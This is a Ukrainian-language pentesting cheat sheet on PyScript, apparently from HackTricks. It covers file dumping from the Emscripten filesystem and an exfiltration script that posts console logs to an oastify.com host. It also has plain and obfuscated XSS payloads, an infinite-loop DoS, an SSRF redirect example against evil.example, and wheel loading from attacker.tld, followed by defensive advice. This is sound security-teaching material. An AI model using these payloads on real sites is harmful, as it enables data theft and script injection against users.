# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="посібник-з-pentesting-pyscript"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>Посібник із пентестингу PyScript

PyScript — це новий фреймворк, розроблений для інтеграції Python в HTML, щоб його можна було використовувати разом із HTML. У цій шпаргалці ви дізнаєтеся, як використовувати PyScript для пентестингу.

### <span class="translation-source-anchor" id="дамп--отримання-файлів-із-віртуальної-файлової-системи-emscripten"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Створення дампів / отримання файлів із віртуальної файлової системи пам’яті Emscripten:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Код:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Результат:

![Посібник із пентестингу PyScript — вивантаження / отримання файлів із файлової системи віртуальної пам’яті Emscripten: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-ексфільтрація-даних-із-віртуальної-файлової-системи-памяті-emscripten-моніторинг-консолі"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Позасмугова ексфільтрація даних із файлової системи віртуальної пам’яті Emscripten (моніторинг консолі)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Код:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Result:

![Дамп / отримання файлів із файлової системи віртуальної пам’яті Emscripten — ексфільтрація даних поза основним каналом із файлової системи віртуальної пам’яті Emscripten (моніторинг консолі): міжсайтовий скриптинг...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-звичайний"></span><span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Міжсайтовий скриптинг (звичайний)

Код:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Результат:

![Позасмугова ексфільтрація даних із віртуальної файлової системи Emscripten (моніторинг консолі) — міжсайтовий скриптинг (звичайний): міжсайтовий скриптинг (обфускований Python)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Міжсайтовий скриптинг (обфускований Python)

Код:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Результат:

![Міжсайтовий скриптинг (звичайний) — міжсайтовий скриптинг (обфускований Python): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Міжсайтовий скриптинг (обфускація JavaScript)

Код:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Результат:

![Міжсайтовий скриптинг (обфускований Python) — міжсайтовий скриптинг (обфускація JavaScript): DoS-атака (нескінченний цикл)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-нескінченний-цикл"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS-атака (нескінченний цикл)

Код:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Результат:

![Міжсайтовий скриптинг (обфускація JavaScript) — DoS-атака (нескінченний цикл):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="нові-вразливості-та-техніки-2023-2025"></span><span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Нові вразливості й техніки (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-через-неконтрольовані-перенаправлення-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Підробка серверних запитів через неконтрольовані перенаправлення (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` ігнорує параметри запиту `redirect` та `retries` під час використання з браузерним транспортом Pyodide. Якщо зловмисник може впливати на цільові URL-адреси, код може переходити за перенаправленнями між доменами, навіть коли він просить urllib3 вимкнути їх, що підриває захист від SSRF.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Оновіть до `urllib3 >= 2.5.0` для Node.js, але не покладайтеся на urllib3 для вимкнення перенаправлень у браузерах; натомість перевіряйте адреси призначення або звіряйте їх зі списком дозволених перед надсиланням запитів.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Завантаження довільних пакетів і атаки на ланцюг постачання

Конфігурація Pyodide у PyScript приймає довільні URL-адреси пакетів wheel у `packages`; якщо зловмисник може змінити цю конфігурацію або впровадити її, подальше імпортування може виконати контрольований зловмисником код Python у браузері жертви.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide може встановлювати суто Python-пакети у форматі wheel з довільних URL без складання пакета для WebAssembly.<sup>[[6]](#references)</sup> Залишайте цю конфігурацію під контролем розробника, створюйте список дозволених точних назв пакетів або URL-адрес і перевіряйте дайджести віддалених wheel-пакетів під час збирання або розгортання.

### <span class="translation-source-anchor" id="зміни-санітизації-виводу-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Зміни в очищенні виводу (2023+)

* У реалізації версії 2022.05.1, використаній у застарілих прикладах, `print()` записує вивід `text/plain` без екранування HTML, тому є вразливим до XSS.<sup>[[8]](#references)</sup>
* Поточний допоміжний засіб `display()` **за замовчуванням екранує HTML** у звичайних рядках; необроблену розмітку потрібно обгорнути в `pyscript.HTML()`.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Використовуйте `display()` для недовірених вхідних даних і не передавайте недовірені рядки до `HTML()`.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>Рекомендовані практики захисту

* **Підтримуйте пакети в актуальному стані** – використовуйте `urllib3 >= 2.5.0` у Node.js і окремо перевіряйте припущення щодо перенаправлень у браузері.<sup>[[4]](#references)</sup>
* **Обмежуйте джерела пакетів** – створіть список дозволених назв PyPI або точних довірених URL-адрес і перевіряйте дайджести віддалених wheel-пакетів під час збирання або розгортання.<sup>[[5]](#references)[[6]](#references)</sup>
* **Посилюйте політику безпеки вмісту** – забороніть вбудований JavaScript (`script-src 'self' 'sha256-…'`), щоб ін’єктовані блоки `<script>` не могли виконуватися.
* **Забороняйте теги `<py-script>` / `<script type="py">`, надані користувачами** – очищуйте HTML на сервері, перш ніж повертати його іншим користувачам.
* **Ізолюйте воркери** – якщо вам не потрібен синхронний доступ до DOM із воркерів, увімкніть прапорець `sync_main_only`, щоб уникнути `SharedArrayBuffer` і пов’язаних із ним вимог до заголовків CORS.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [Документація вбудованих засобів PyScript – `display` і `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy — Мистецтво поєднання вразливостей (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [Повідомлення про безпеку urllib3 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [Документація з конфігурації PyScript – пакети та `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Завантаження пакетів](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [Реалізація `pyscript.py` у PyScript 2022.05.1](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
